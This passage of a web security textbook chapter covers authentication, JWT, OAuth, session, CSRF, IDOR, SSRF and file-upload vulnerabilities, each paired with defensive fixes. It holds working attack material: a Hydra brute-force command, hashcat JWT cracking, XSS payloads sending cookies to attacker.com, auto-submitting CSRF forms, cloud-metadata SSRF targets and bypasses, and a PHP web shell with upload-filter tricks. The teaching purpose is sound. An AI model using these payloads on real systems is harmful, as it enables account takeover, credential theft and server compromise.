# Jinja2 sandboxed environment
from jinja2.sandbox import SandboxedEnvironment

env = SandboxedEnvironment()
template = env.from_string(user_template)  # Restricted execution
result = template.render(context)
```

3. **Use safe alternatives.** Logic-less templates like Mustache or Handlebars (without helpers) provide much less attack surface.

4. **Input validation.** Reject template syntax characters (`{{`, `}}`, `${`, `<%`) from user input if templates are not user-configurable.

---

## 5.7 Authentication and Session Management Vulnerabilities

Authentication is the process of verifying identity. Session management is how that verified identity persists across multiple requests. Weaknesses in either layer allow attackers to gain unauthorized access to accounts, often without needing a user's password.

---

### 5.7.1 Authentication Weaknesses

#### Brute Force and No Account Lockout

Without rate limiting or lockout, an attacker can systematically try passwords at machine speed:

```
# Hydra brute force example
hydra -l admin@example.com -P /usr/share/wordlists/rockyou.txt       https://example.com/login       -m "POST:/login:email=^USER^&password=^PASS^:Invalid credentials"
```

A typical brute force can try 1,000+ passwords per second. A 6-character lowercase password (308 million combinations) falls in minutes.

#### Timing Attack: Username Enumeration via Response Time

Many applications compute password hashes only for valid usernames, creating a measurable timing difference:

```
Valid username + wrong password:
  1. Database lookup: found (10ms)
  2. bcrypt hash compare: (300ms)  ← expensive
  Total: ~310ms

Invalid username:
  1. Database lookup: not found (10ms)
  2. Return early (0ms)
  Total: ~10ms
```

An attacker measures response times to enumerate valid usernames:

```python
import requests
import time

usernames = ["admin", "user1", "alice", "bob", "john"]
results = {}

for user in usernames:
    start = time.time()
    requests.post("https://target.com/login", 
                  data={"username": user, "password": "wrongpassword"})
    elapsed = time.time() - start
    results[user] = elapsed
    print(f"{user}: {elapsed:.3f}s")

# Valid usernames show ~300ms; invalid show ~10ms
```

**Fix:** Always perform hash comparison regardless of username validity (use a dummy hash).

#### Username Enumeration via Different Error Messages

```
Login with valid username, wrong password:
  → "The password you entered is incorrect."

Login with invalid username:
  → "No account found with that email address."
```

The second message leaks that the account doesn't exist. An attacker can enumerate valid accounts.

**Fix:** Use generic messages: "Invalid username or password." for all failures.

#### Predictable Password Reset Tokens

```python
# VULNERABLE: timestamp-based token
import time
token = str(int(time.time()))  # 1718553600 — easily guessed

# VULNERABLE: sequential token
token = str(user_id + request_counter)  # 10045 — enumerable

# SECURE: cryptographically random
import secrets
token = secrets.token_urlsafe(32)  # 256-bit random token
```

#### Password Reset Host Header Injection

This attack poisons the reset email by manipulating the HTTP `Host` header:

```
Normal reset request:
  POST /reset-password
  Host: example.com
  Body: email=victim@example.com

  → Email sent: "Click here: https://example.com/reset?token=abc123"
```

```
Attacker's poisoned request:
  POST /reset-password
  Host: attacker.com              ← manipulated
  Body: email=victim@example.com

  → Email sent: "Click here: https://attacker.com/reset?token=abc123"
  → Victim clicks → token sent to attacker.com → attacker resets password
```

Attack flow:

```
  Attacker                    Target Server                    Victim
     |                              |                             |
     |-- POST /reset                |                             |
     |   Host: attacker.com  ------>|                             |
     |                              |                             |
     |                              |-- Send email to victim      |
     |                              |   Link: attacker.com/reset? |
     |                              |   token=SECRET_TOKEN        |
     |                              |                             |
     |                              |             Victim clicks ->|
     |<-- GET /reset?token=SECRET   |                             |
     |    (victim's browser sent    |                             |
     |     request to attacker.com) |                             |
     |                              |                             |
  Attacker now has reset token;
  uses it on example.com to take over account
```

**Fix:** Hardcode the application domain for password reset links; never derive it from the `Host` header.

#### Security Questions (Knowledge-Based Authentication)

Security questions are easily defeated:

- "What was your first pet's name?" → OSINT (social media, obituaries)
- "What high school did you attend?" → LinkedIn profile
- "What is your mother's maiden name?" → Public records, genealogy sites
- "What street did you grow up on?" → Facebook, Google Street View memories

**Fix:** Eliminate security questions. Use time-based OTP (TOTP), hardware tokens, or email-based recovery with strong random tokens.

#### Default Credentials

Many organizations deploy systems without changing default credentials:

| System | Username | Password |
|---|---|---|
| Many admin panels | admin | admin |
| WordPress | admin | password |
| MySQL | root | (empty) |
| Cisco IOS | (none) | cisco |
| Jenkins (old) | admin | (empty/password) |
| Tomcat Manager | tomcat | tomcat |
| JIRA (old) | admin | admin |
| Printers | admin | 1234 |
| Routers | admin | admin |
| MongoDB (old) | (none) | (none) |

Default credentials databases: https://www.defaultpassword.com, CIRT.net

**Fix:** Change all credentials before deployment; enforce password change on first login; credential scanning in CI/CD pipelines.

---

### 5.7.2 JWT Vulnerabilities

JSON Web Tokens (JWT) are widely used for stateless authentication. They consist of three Base64URL-encoded parts separated by dots:

```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJ1c2VyIiwicm9sZSI6InVzZXIifQ.HMAC_SIGNATURE
        HEADER                                    PAYLOAD                    SIGNATURE

Decoded Header:  {"alg": "HS256", "typ": "JWT"}
Decoded Payload: {"sub": "user", "role": "user", "iat": 1718553600, "exp": 1718640000}
```

The signature is what prevents tampering — unless there's a vulnerability.

#### Algorithm None Attack

Some JWT libraries accept `"alg": "none"`, meaning no signature verification:

```
Step 1: Take a valid JWT
  eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJ1c2VyIiwicm9sZSI6InVzZXIifQ.VALID_SIGNATURE

Step 2: Decode and modify header
  {"alg": "none", "typ": "JWT"}
  Base64URL: eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0

Step 3: Modify payload to escalate
  {"sub": "user", "role": "admin"}
  Base64URL: eyJzdWIiOiJ1c2VyIiwicm9sZSI6ImFkbWluIn0

Step 4: Assemble with empty signature
  eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJ1c2VyIiwicm9sZSI6ImFkbWluIn0.
                                                                                    ^ empty
```

If the server accepts this token, any user can forge any claims. 

**Fix:** Explicitly reject `alg: none`. Specify allowed algorithms in your validation configuration:

```python
import jwt

# WRONG — accepts any algorithm including "none"
decoded = jwt.decode(token, key, algorithms=None)  

# CORRECT — explicit allowlist
decoded = jwt.decode(token, key, algorithms=["HS256"])
```

#### Algorithm Confusion Attack (RS256 → HS256)

This attack exploits servers configured to use RS256 (asymmetric, RSA) that don't enforce algorithm type:

```
RS256 (how it's supposed to work):
  Sign:    RSA_private_key signs token
  Verify:  RSA_public_key verifies signature

Attack (switching to HS256):
  Server has RS256 configured; public key is accessible
  (commonly at /.well-known/jwks.json or /oauth/certs)

  Attacker:
  1. Download server's RSA public key
  2. Create new JWT with header: {"alg": "HS256"}
  3. Sign the JWT using the public key as the HMAC secret
  4. Send forged token to server

  Server:
  1. Reads header: alg = HS256
  2. Verifies using its "HMAC secret"
  3. If vulnerable: uses the RSA public key as the HMAC secret
  4. Verification succeeds! Attacker is authenticated as anyone
```

Attack diagram:

```
  +------------------+         Fetch public key          +------------------+
  |    Attacker      | ---------------------------------> |   Target Server  |
  +------------------+ <--------------------------------- +------------------+
           |           GET /.well-known/jwks.json              |
           |           RSA_PUBLIC_KEY returned                  |
           |                                                    |
           | Forge JWT:                                         |
           | header: {"alg": "HS256"}                          |
           | payload: {"role": "admin"}                        |
           | signature: HMAC-SHA256(header.payload,            |
           |                        RSA_PUBLIC_KEY)            |
           |                                                    |
           |---------- Send forged JWT ----------------------->|
           |                                                    |
           |                               Server verifies:    |
           |                               alg=HS256?          |
           |                               HMAC(data, public_key)?
           |                               ✓ valid!            |
           |<---------- 200 OK: Admin access granted ----------|
```

**Fix:** Never use algorithm from the token header. Explicitly specify the expected algorithm in server-side configuration.

#### Weak HMAC Secret Cracking

If using HS256, the security relies entirely on the secrecy and strength of the signing key. Weak secrets can be cracked offline:

```bash
# Collect JWT from intercepted traffic or API response
JWT="eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJ1c2VyIn0.SIGNATURE"

# Crack with hashcat (mode 16500 = JWT)
hashcat -a 0 -m 16500 $JWT /usr/share/wordlists/rockyou.txt

# Also try common secrets
hashcat -a 0 -m 16500 $JWT -1 ?l?d ?1?1?1?1?1?1  # 6-char alphanumeric brute force
```

Common weak secrets found in the wild:

```
secret
password
123456
changeme
jwt_secret
mysecret
[library name]       (e.g., "jsonwebtoken", "jjwt")
[application name]
(empty string)
```

**Fix:** Use a cryptographically random secret of at least 256 bits for HS256:

```python
import secrets
jwt_secret = secrets.token_hex(32)  # 256-bit random key
```

#### JWK Header Injection

The `jwk` header parameter allows embedding a JSON Web Key directly in the JWT. Vulnerable servers use this embedded key for verification instead of their trusted key:

```json
{
  "alg": "RS256",
  "typ": "JWT",
  "jwk": {
    "kty": "RSA",
    "n": "ATTACKER_MODULUS",
    "e": "AQAB",
    "d": "ATTACKER_PRIVATE_EXPONENT"
  }
}
```

The attacker generates their own RSA key pair, embeds the public key in the JWT header, signs the token with their private key, and a vulnerable server trusts the embedded key.

**Fix:** Ignore the `jwk` header parameter. Only use keys from a trusted, server-side key store.

#### JKU / X5U Header Injection

The `jku` (JWK Set URL) and `x5u` (X.509 Certificate URL) headers tell the server where to fetch the verification key:

```json
{
  "alg": "RS256",
  "jku": "https://attacker.com/jwks.json"
}
```

Attacker hosts `jwks.json` containing their public key, signs the token with their private key. Vulnerable server fetches attacker's JWK Set and uses it for verification.

**Fix:** Ignore `jku`/`x5u` headers, or validate the URL against a strict allowlist of trusted key sources.

#### KID (Key ID) Injection

The `kid` parameter identifies which key to use for verification. If this value is used in a database query or file path lookup:

```json
{"alg": "HS256", "kid": "../../dev/null"}
```

The server reads `/dev/null` (empty file) as the HMAC secret. An empty-string HMAC secret is trivially known to the attacker.

SQLi via kid:

```json
{"alg": "HS256", "kid": "xxx' UNION SELECT 'attacker_secret' -- -"}
```

Server uses `attacker_secret` as the HMAC key, which the attacker knows, allowing them to sign arbitrary payloads.

**Fix:** Treat `kid` as an untrusted index into a fixed, server-side key registry. Never pass `kid` directly to SQL queries or file system operations.

#### JWT Defense Summary

| Vulnerability | Prevention |
|---|---|
| Algorithm None | Explicit allowlist: `algorithms=["HS256"]` |
| Algorithm Confusion | Pin expected algorithm server-side; never read from token |
| Weak secret | 256+ random bits; never use known strings |
| JWK header injection | Ignore embedded `jwk`; use trusted key store |
| JKU/X5U injection | Ignore `jku`/`x5u`; pin key source |
| KID injection | Sanitize `kid`; use as index not query |
| Token theft | Short expiry; HttpOnly cookies; revocation mechanism |

---

### 5.7.3 OAuth 2.0 Vulnerabilities

OAuth 2.0 is an authorization framework widely used for "Login with Google/Facebook/GitHub." Misimplementations create serious vulnerabilities.

#### Open Redirect in redirect_uri

OAuth flow: server sends authorization code to `redirect_uri` parameter. If the server allows wildcard or loose matching:

```
Legitimate: redirect_uri=https://app.com/callback
Attack:     redirect_uri=https://app.com/logout?next=https://attacker.com

Server validates: "starts with https://app.com" — passes!
Authorization code sent to: https://app.com/logout?next=https://attacker.com
App follows redirect to attacker.com with code in Referer header

Attacker exchanges code for access token → account access
```

#### Missing State Parameter → CSRF

The `state` parameter binds the OAuth flow to the user's session, preventing CSRF:

```
Without state:
  Attacker initiates OAuth flow, gets authorization URL
  Attacker sends this URL to victim as a link
  Victim clicks, authenticates with OAuth provider
  Provider redirects to: app.com/callback?code=VICTIM_CODE
  App links this OAuth account to whoever is currently logged in
  If victim was logged in: attacker's OAuth account now linked to victim's account
  Attacker can now log in as victim via OAuth
```

**Attack use case:** Attacker can link their Google account to victim's account on the target application.

#### Authorization Code Interception

If `redirect_uri` validation is too loose:

```
Registered URIs: https://app.com/*
Accepted URI:    https://app.com/anything

Attack: Use redirect to a page with an external resource:
  redirect_uri=https://app.com/page-with-external-image

Code appears in Referer header when browser loads external resources:
  Referer: https://app.com/callback?code=AUTH_CODE&state=xxx
  → Leaked to external server
```

#### Access Token in URL

Tokens in URLs appear in:
- Browser history
- Server-side access logs
- Proxy logs
- Referer headers (when navigating away)
- Analytics and monitoring tools

OAuth 2.0 implicit flow (now deprecated) put tokens in URL fragments:
```
https://app.com/#access_token=SECRET_TOKEN&token_type=bearer
```

**Fix:** Use authorization code flow with PKCE; deliver tokens in response body, not URL.

#### OAuth Defense

- **Exact `redirect_uri` matching:** Register and validate exact URIs, not patterns
- **Require `state` parameter:** Cryptographically random, tied to session
- **Use PKCE for public clients:** Proof Key for Code Exchange prevents code interception
- **Short-lived authorization codes:** 60 seconds maximum
- **Bind tokens to client:** Validate `client_id` matches token

---

### 5.7.4 Session Management

A session ID is a secret that proves "I am the user who authenticated at time T." Its security properties determine whether an attacker can impersonate authenticated users.

#### Session ID Requirements

A secure session ID must be:
- **128 bits minimum** of entropy (256 bits preferred)
- **Cryptographically random** (not predictable from time, IP, user ID)
- **Unique per session** (never reused)
- **Delivered only over HTTPS** (never in URLs)

```python
import secrets

# SECURE: cryptographically random session ID
session_id = secrets.token_urlsafe(32)  # 256 bits of randomness

# INSECURE: predictable patterns
session_id = str(user_id) + str(timestamp)  # guessable
session_id = hashlib.md5(username).hexdigest()  # deterministic
```

#### Session Fixation

Attacker sets a known session ID before the victim authenticates:

```
Attack sequence:
1. Attacker visits https://target.com/login
   Server sets: Set-Cookie: session=KNOWN_ID
2. Attacker sends victim a link:
   https://target.com/login?session=KNOWN_ID
   (or tricks victim into visiting with that session cookie)
3. Victim logs in at target.com with session=KNOWN_ID
   Server authenticates victim but keeps SAME session ID
4. Attacker uses KNOWN_ID cookie → authenticated as victim!
```

**Fix:** Regenerate session ID immediately after authentication:

```python
# Python Flask example
from flask import session
import secrets

@app.route('/login', methods=['POST'])
def login():
    # ... verify credentials ...
    if credentials_valid:
        # CRITICAL: regenerate session before storing auth state
        session.clear()
        session['user_id'] = user.id
        # Flask automatically generates new session ID after clear()
```

#### Session Hijacking via XSS

```javascript
// XSS payload to steal session cookie
document.location='https://attacker.com/steal?c='+document.cookie;

// Or using fetch (no page navigation)
fetch('https://attacker.com/steal?c='+btoa(document.cookie));
```

This only works if the session cookie is **not** HttpOnly.

#### Cookie Security Flags

Every session cookie must have appropriate security flags:

| Flag | Effect | Required For |
|---|---|---|
| `HttpOnly` | JavaScript cannot access cookie | Prevents XSS-based theft |
| `Secure` | Cookie sent over HTTPS only | Prevents network eavesdropping |
| `SameSite=Strict` | Never sent cross-site | Full CSRF protection |
| `SameSite=Lax` | Sent on top-level navigation | Chrome default; partial CSRF protection |
| `SameSite=None; Secure` | Sent cross-site | Legitimate cross-site use cases only |
| `Domain` | Cookie scope | Limit to specific subdomains |
| `Path` | Cookie scope | Limit to specific paths |

```http
Set-Cookie: session=abc123; HttpOnly; Secure; SameSite=Strict; Path=/; Max-Age=3600
```

**SameSite attribute behavior:**

- `Strict`: Cookie never sent on any cross-site request (even links from other sites)
- `Lax`: Cookie sent when user navigates via top-level link (GET), not on POST forms, images, or iframes from other sites
- `None`: Cookie always sent (requires `Secure` flag)

`SameSite=Strict` provides the strongest CSRF protection but may break legitimate cross-site linking behavior (user clicking a link to your site from another site won't be recognized as logged in on first request).

---

## 5.8 CSRF, Access Control, and Business Logic

### 5.8.1 CSRF (Cross-Site Request Forgery)

CSRF tricks a victim's authenticated browser into making unauthorized requests to a target application. The browser automatically includes cookies (including session tokens) with every request to the target domain — the attacker's site exploits this behavior.

**The fundamental problem:** Browsers attach credentials (cookies) to requests based on the *destination*, not the *source*.

#### The Bank Transfer Analogy

Imagine you're logged into your bank at `bank.com`. You open an email with this content:

```html
<!-- In email or attacker-controlled page -->
<img src="https://bank.com/transfer?to=attacker&amount=10000">
```

When your email client renders the page, your browser makes a GET request to `bank.com` — with your session cookie automatically attached. The bank sees an authenticated request and transfers money.

#### Attack Flow Diagram

```
  Victim's Browser                Attacker's Website              Target Bank
         |                               |                              |
         |-- Visit evil.com -----------> |                              |
         |<-- Evil page with hidden form -|                              |
         |                                                              |
         | Browser auto-submits form:                                   |
         |-- POST /transfer                                            ->|
         |   Cookie: session=VICTIM_SESSION                             |
         |   Body: to=attacker&amount=10000                             |
         |                                                              |
         |                                              Sees valid auth |
         |                                              Transfers $10k  |
         |<-- 200 OK (transfer complete) ------------------------------ |
```

#### GET CSRF (Bad Practice in Applications)

Any state-changing GET endpoint is vulnerable:

```html
<!-- Attacker embeds these in any page the victim visits -->
<img src="https://bank.com/transfer?to=attacker&amount=10000" style="display:none">
<link rel="stylesheet" href="https://app.com/delete-account">
<script src="https://social.com/post?content=I+was+hacked"></script>
```

**Principle:** GET requests must NEVER cause state changes (idempotency).

#### POST CSRF via Auto-Submitted Form

```html
<!-- Attacker hosts this page -->
<html>
<body onload="document.forms[0].submit()">
  <form action="https://bank.com/transfer" method="POST">
    <input type="hidden" name="to" value="attacker_account">
    <input type="hidden" name="amount" value="10000">
    <input type="hidden" name="currency" value="USD">
  </form>
</body>
</html>
```

When victim visits attacker's page, form auto-submits to bank.com with victim's cookies.

#### JSON CSRF

JSON endpoints are partially protected by the browser's CORS preflight mechanism, but only if the server properly validates `Content-Type`:

```javascript
// Attacker's page — this IS blocked by CORS preflight (preflight required for application/json)
fetch("https://bank.com/api/transfer", {
    method: "POST",
    headers: {"Content-Type": "application/json"},
    body: JSON.stringify({to: "attacker", amount: 10000}),
    credentials: "include"
});
// Preflight OPTIONS request → CORS policy blocks cross-origin → safe
```

But if the server accepts `text/plain` Content-Type for JSON:

```javascript
// This bypasses preflight (simple request — no preflight for text/plain)
fetch("https://bank.com/api/transfer", {
    method: "POST",
    headers: {"Content-Type": "text/plain"},  // no preflight
    body: JSON.stringify({to: "attacker", amount: 10000}),
    credentials: "include"
});
// No preflight, credentials included → CSRF possible if server doesn't validate Content-Type
```

#### CSRF Defense Strategies

**1. Synchronizer Token Pattern (CSRF Tokens)**

Server generates a unique, unpredictable value per form (or per session) and validates it on submission:

```html
<form action="/transfer" method="POST">
  <input type="hidden" name="csrf_token" value="k9s2mXpL3nT8vQ4rH7wY">
  <input name="to" value="">
  <input name="amount" value="">
</form>
```

```python
# Server-side validation
def transfer(request):
    token_from_form = request.POST.get('csrf_token')
    expected_token = session['csrf_token']
    if not secrets.compare_digest(token_from_form, expected_token):
        raise CSRFValidationError("Invalid CSRF token")
    # ... process transfer
```

Attacker cannot know or predict the CSRF token (it's in the HTML the victim received, not accessible cross-origin due to SOP).

**2. SameSite=Strict Cookies (Strongest)**

```http
Set-Cookie: session=abc123; SameSite=Strict; Secure; HttpOnly
```

With `SameSite=Strict`, the browser will never send the cookie on cross-site requests. CSRF is completely prevented without any server-side token management.

**3. Double-Submit Cookie**

Server sets CSRF token in a cookie AND requires it in the request body. Attacker can't read the cookie (SOP) so can't put the right value in the body:

```http
Set-Cookie: csrf_token=random_value; Secure; SameSite=Lax
```

```html
<input type="hidden" name="csrf_token" value="random_value">
<!-- Same value in cookie and form field -->
```

**4. Origin / Referer Header Validation**

```python
def validate_origin(request):
    origin = request.headers.get('Origin')
    referer = request.headers.get('Referer')
    
    allowed = ['https://app.example.com']
    
    if origin and origin not in allowed:
        raise CSRFError("Invalid Origin")
    
    if not origin and referer:
        if not referer.startswith('https://app.example.com'):
            raise CSRFError("Invalid Referer")
```

Limitation: Referer can be suppressed; Origin may not always be present.

**5. Custom Request Header (AJAX only)**

```javascript
// Any non-standard header triggers CORS preflight
fetch('/api/transfer', {
    method: 'POST',
    headers: {
        'X-Requested-With': 'XMLHttpRequest',  // custom header
        'Content-Type': 'application/json'
    },
    credentials: 'include',
    body: JSON.stringify(data)
});
```

Cross-origin scripts cannot add custom headers without a preflight, and a properly configured CORS policy blocks cross-origin preflights.

#### CSRF vs CORS vs XSS Comparison

| Concept | What is attacked | Mechanism | Requires JS? | Defense |
|---|---|---|---|---|
| CSRF | Server actions | Victim's browser makes authenticated request | No | CSRF tokens, SameSite |
| CORS | Data access | Cross-origin script reads API response | Yes | CORS headers |
| XSS | Victim's browser | Injected script runs in victim's browser | Yes | CSP, output encoding |
| CSRF + XSS | Both | XSS bypasses CSRF tokens | Yes | Prevent XSS first |

---

### 5.8.2 IDOR / BOLA (Insecure Direct Object Reference / Broken Object Level Authorization)

IDOR is the top vulnerability in APIs (OWASP API Security Top 10 #1: Broken Object Level Authorization / BOLA). It occurs when an application uses user-controlled identifiers to directly access objects without verifying that the requesting user is authorized to access that specific object.

#### Basic IDOR Example

```
Legitimate request (Alice accessing her own order):
  GET /api/orders/12345
  Cookie: session=alice_session
  Response: {"order_id": 12345, "user_id": 1001, "items": [...], "total": 99.99}

IDOR attack (Alice accessing Bob's order):
  GET /api/orders/12346
  Cookie: session=alice_session   ← same Alice session
  Response: {"order_id": 12346, "user_id": 1002, "items": [...], "total": 149.99}
  ← Server returned Bob's order without checking authorization!
```

The server validated that Alice is authenticated but not that Alice is authorized to view order 12346.

#### GUID-Based IDOR

UUIDs appear random but may not protect against IDOR:

```
GET /api/users/550e8400-e29b-41d4-a716-446655440000/profile

UUIDs may be:
- Leaked in other API responses (e.g., "created_by": "550e8400-...")
- Enumerable via predictable v1 UUIDs (time-based)
- Found in error messages or logs
```

**Chained IDOR:** API endpoint A reveals IDs that API endpoint B is vulnerable to:

```
Step 1: GET /api/activity-feed
  → Returns: {"events": [{"user_id": "550e8400-...", "action": "purchased"}]}
  
Step 2: Use leaked user_id in vulnerable endpoint:
  GET /api/users/550e8400-.../payment-methods
  → Returns victim's credit cards!
```

#### Vertical vs Horizontal Privilege Escalation

```
Horizontal IDOR:                          Vertical IDOR (privilege escalation):
  Same role, different user's data          Lower role accesses higher-role resources

  User A accesses User B's profile          Regular user accesses admin endpoint
  Customer sees another customer's orders   Employee accesses manager's salary data

  GET /api/users/[OTHER_USER_ID]            GET /api/admin/users
  GET /api/messages/[OTHER_CONV_ID]         POST /api/users/promote-to-admin
```

#### Testing Methodology

1. **Create two accounts** (e.g., user1 and user2)
2. **Log in as user1**, create resources, note their IDs
3. **Log in as user2**, attempt to access user1's resource IDs
4. **Automate with Burp Intruder:** Capture request with ID, use Intruder to iterate through ID range
5. **Check all HTTP methods:** GET might be protected, but PUT/DELETE might not be
6. **Test nested resources:** `/api/users/1/orders/2` — change both `1` and `2`

#### Defense

```python
# WRONG: only checks authentication
@app.route('/api/orders/<int:order_id>')
@require_login
def get_order(order_id):
    order = Order.query.get(order_id)
    return jsonify(order.to_dict())

# CORRECT: checks authorization (ownership)
@app.route('/api/orders/<int:order_id>')
@require_login
def get_order(order_id):
    order = Order.query.filter_by(
        id=order_id,
        user_id=current_user.id  # Must belong to requesting user
    ).first_or_404()
    return jsonify(order.to_dict())
```

Additional defenses:
- **Indirect references:** Map external IDs (random tokens) to internal IDs server-side
- **Central authorization layer:** All resource access goes through authz service
- **Comprehensive logging:** Log all authorization failures with user ID and attempted resource
- **Rate limiting:** Slow down automated scanning

---

### 5.8.3 SSRF (Server-Side Request Forgery)

SSRF allows an attacker to induce the server to make HTTP requests to an attacker-specified destination. The server's request originates from the internal network, bypassing perimeter firewalls and accessing services unreachable from the internet.

#### Basic SSRF Attack Flow

```
  Internet                    DMZ / Application Server          Internal Network
     |                                |                                |
  Attacker                     Web Application                  Internal Services
     |                                |                          http://localhost/admin
     |                                |                          http://192.168.1.0/24
     |                                |                          AWS Metadata Service
     |                                |                          Kubernetes API
     |                                |
     |-- POST /fetch-url -----------> |
     |   url=http://internal-api/     |
     |                                |-- HTTP GET http://internal-api/ -->|
     |                                |<-- Response: secret data ----------|
     |<-- 200 OK: secret data --------|
     |                                |
  Attacker receives internal
  service response
```

#### High-Value Internal Targets

```
# Application internals
http://localhost/admin                    → Admin panels bound to localhost only
http://127.0.0.1:8080/actuator/env       → Spring Boot actuator (credentials in env)
http://127.0.0.1:9200/_cat/indices       → Elasticsearch (unauthenticated by default)

# Internal network
http://192.168.1.1/                       → Router/switch admin interface
http://10.0.0.1/admin                     → Internal admin panel
http://172.16.0.0/16                      → Network scan for internal services

# Cloud provider metadata services (CRITICAL)
http://169.254.169.254/latest/meta-data/iam/security-credentials/
  → AWS: Returns temporary IAM credentials (access key, secret, session token)

http://169.254.169.254/latest/user-data/
  → AWS: User data scripts (may contain hardcoded secrets)

http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
  → GCP: Returns OAuth access token (requires Metadata-Flavor: Google header)

http://169.254.169.254/metadata/instance?api-version=2021-02-01
  → Azure: Returns instance metadata including managed identity tokens

# Kubernetes
http://kubernetes.default.svc/api/v1/namespaces/default/secrets
  → Kubernetes API (if running inside cluster without proper RBAC)

# Other common targets
http://localhost:5984/                    → CouchDB (may be unauthenticated)
http://localhost:6379/                    → Redis (auth bypass via HTTP)
http://localhost:2375/containers/json     → Docker daemon API
```

#### SSRF Bypass Techniques

Applications often try to block SSRF with IP blocklists. These can be bypassed:

| Technique | Example | Bypasses |
|---|---|---|
| IPv6 localhost | `http://[::1]/` | 127.0.0.1 filter |
| Decimal IP | `http://2130706433/` | 127.0.0.1 string match |
| Octal IP | `http://0177.0.0.1/` | Dotted decimal filter |
| Hex IP | `http://0x7f000001/` | Decimal IP filter |
| URL encoding | `http://127.0.0.%31/` | Simple string match |
| Short hostname | `http://localtest.me/` | IP-based filter (DNS → 127.0.0.1) |
| CNAME to localhost | Custom DNS | IP check without DNS re-resolve |
| Redirect | `http://attacker.com → 302 → http://192.168.1.1` | URL validation (redirect followed) |
| DNS rebinding | Resolve to allowed IP first, then 127.0.0.1 | Pre-request IP check |
| URL @ trick | `http://evil.com@127.0.0.1/` | Naive hostname parsing |

#### Blind SSRF Detection

When the server doesn't return the fetched content, use out-of-band detection:

```
Tools:
- Burp Collaborator (built into Burp Suite Pro)
- interactsh: https://app.interactsh.com (free, open source)
- webhook.site
- requestbin.com

Payload: http://UNIQUE-ID.oast.me/
  → Check interactsh dashboard for DNS/HTTP callbacks
  → Confirms SSRF even without seeing response content
```

#### Defense

```python
import ipaddress
import urllib.parse
import socket

ALLOWED_SCHEMES = {'http', 'https'}
BLOCKED_NETWORKS = [
    ipaddress.ip_network('127.0.0.0/8'),      # Loopback
    ipaddress.ip_network('10.0.0.0/8'),        # Private class A
    ipaddress.ip_network('172.16.0.0/12'),     # Private class B
    ipaddress.ip_network('192.168.0.0/16'),    # Private class C
    ipaddress.ip_network('169.254.0.0/16'),    # Link-local (metadata)
    ipaddress.ip_network('::1/128'),           # IPv6 loopback
    ipaddress.ip_network('fc00::/7'),          # IPv6 private
]

def validate_url_for_ssrf(url):
    parsed = urllib.parse.urlparse(url)
    
    # Only allow http and https
    if parsed.scheme not in ALLOWED_SCHEMES:
        raise ValueError(f"Scheme not allowed: {parsed.scheme}")
    
    # Resolve hostname to IP
    try:
        ip = socket.gethostbyname(parsed.hostname)
    except socket.gaierror:
        raise ValueError("Cannot resolve hostname")
    
    # Check against blocked networks
    ip_addr = ipaddress.ip_address(ip)
    for network in BLOCKED_NETWORKS:
        if ip_addr in network:
            raise ValueError(f"IP {ip} is in blocked range {network}")
    
    return url  # Safe to fetch
```

**Additional controls:**
- Deploy dedicated egress proxy with allowlist for permitted external destinations
- Use cloud IMDS protection: require `Metadata-Flavor: Google` header (GCP), IMDSv2 token for AWS (EC2 metadata requires PUT request first)
- Disable unused URL schemes at the HTTP client level (block `file://`, `dict://`, `gopher://`)
- Network segmentation: application servers should not have direct access to management networks

---

## 5.9 File Upload, Deserialization, and Cache Attacks

### 5.9.1 File Upload Vulnerabilities

File upload functionality is a common path to Remote Code Execution (RCE). The goal is to upload a file containing malicious code and then trigger its execution by requesting it from the web server.

#### The Attacker's Objective

```
Step 1: Upload shell.php to web server
Step 2: Request https://target.com/uploads/shell.php
Step 3: Web server executes PHP → shell runs with web server privileges
Step 4: Full server compromise
```

A PHP web shell provides interactive OS command execution:

```php
<?php system($_GET['cmd']); ?>
// Usage: /uploads/shell.php?cmd=id
// Returns: uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

#### Extension Bypass Techniques

Applications commonly filter by file extension. Multiple bypass techniques exist:

**Double extension:**
```
shell.php.jpg
Upload filename: shell.php.jpg
Apache misconfiguration: if mod_mime processes both, .php takes precedence
```

**Case variation:**
```
shell.pHp
shell.PHP
shell.Php
```

**Alternative PHP extensions** (may be configured to execute as PHP):
```
shell.php5
shell.phtml
shell.phar
shell.php7
shell.php3
shell.shtml
```

**Null byte injection** (older PHP/web servers):
```
shell.php%00.jpg
Server sees: shell.php (string terminates at null byte)
Extension check sees: .jpg
```

**Content-Type bypass:**
```
Filename:     shell.php
Content-Type: image/jpeg   ← set by attacker (not validated by server)
```

**Magic byte injection:**
```
PHP file prepended with JPEG magic bytes:
  FF D8 FF E0 00 10 4A 46  (JPEG header)
  ...followed by PHP code...

Server checks magic bytes → thinks it's JPEG
PHP interpreter executes the PHP portion
```

**Apache .htaccess upload:**
```apache
# Upload an .htaccess file to uploads directory with this content:
AddType application/x-httpd-php .jpg

# Now all .jpg files in that directory execute as PHP
# Upload shell.jpg → executes as PHP
```

#### Path Traversal in Upload Filename

If the server uses the client-supplied filename when saving:

```
Malicious filename: ../../../var/www/html/shell.php
URL-encoded:        ..%2F..%2F..%2Fvar%2Fwww%2Fhtml%2Fshell.php

Server saves file to: /var/upload/../../var/www/html/shell.php
                                = /var/www/html/shell.php (webroot!)
```

Web server now serves the uploaded PHP file directly.

#### Defense: Secure File Upload Handling

```python
import os
import uuid
import magic    # python-magic: libmagic bindings
import hashlib
from pathlib import Path

ALLOWED_MIME_TYPES = {'image/jpeg', 'image/png', 'image/gif', 'image/webp'}
MAX_FILE_SIZE = 5 * 1024 * 1024  # 5MB
UPLOAD_DIR = Path('/var/app/uploads/')  # Outside webroot

def handle_file_upload(file_data, original_filename):
    # 1. Check file size
    if len(file_data) > MAX_FILE_SIZE:
        raise ValueError("File too large")
    
    # 2. Verify MIME type via magic bytes (not Content-Type header, not extension)
    mime = magic.from_buffer(file_data, mime=True)
    if mime not in ALLOWED_MIME_TYPES:
        raise ValueError(f"File type not allowed: {mime}")
    
    # 3. Generate random filename — completely ignore original
    safe_extension = {'image/jpeg': '.jpg', 'image/png': '.png',
                      'image/gif': '.gif', 'image/webp': '.webp'}[mime]
    new_filename = str(uuid.uuid4()) + safe_extension
    
    # 4. Save outside webroot
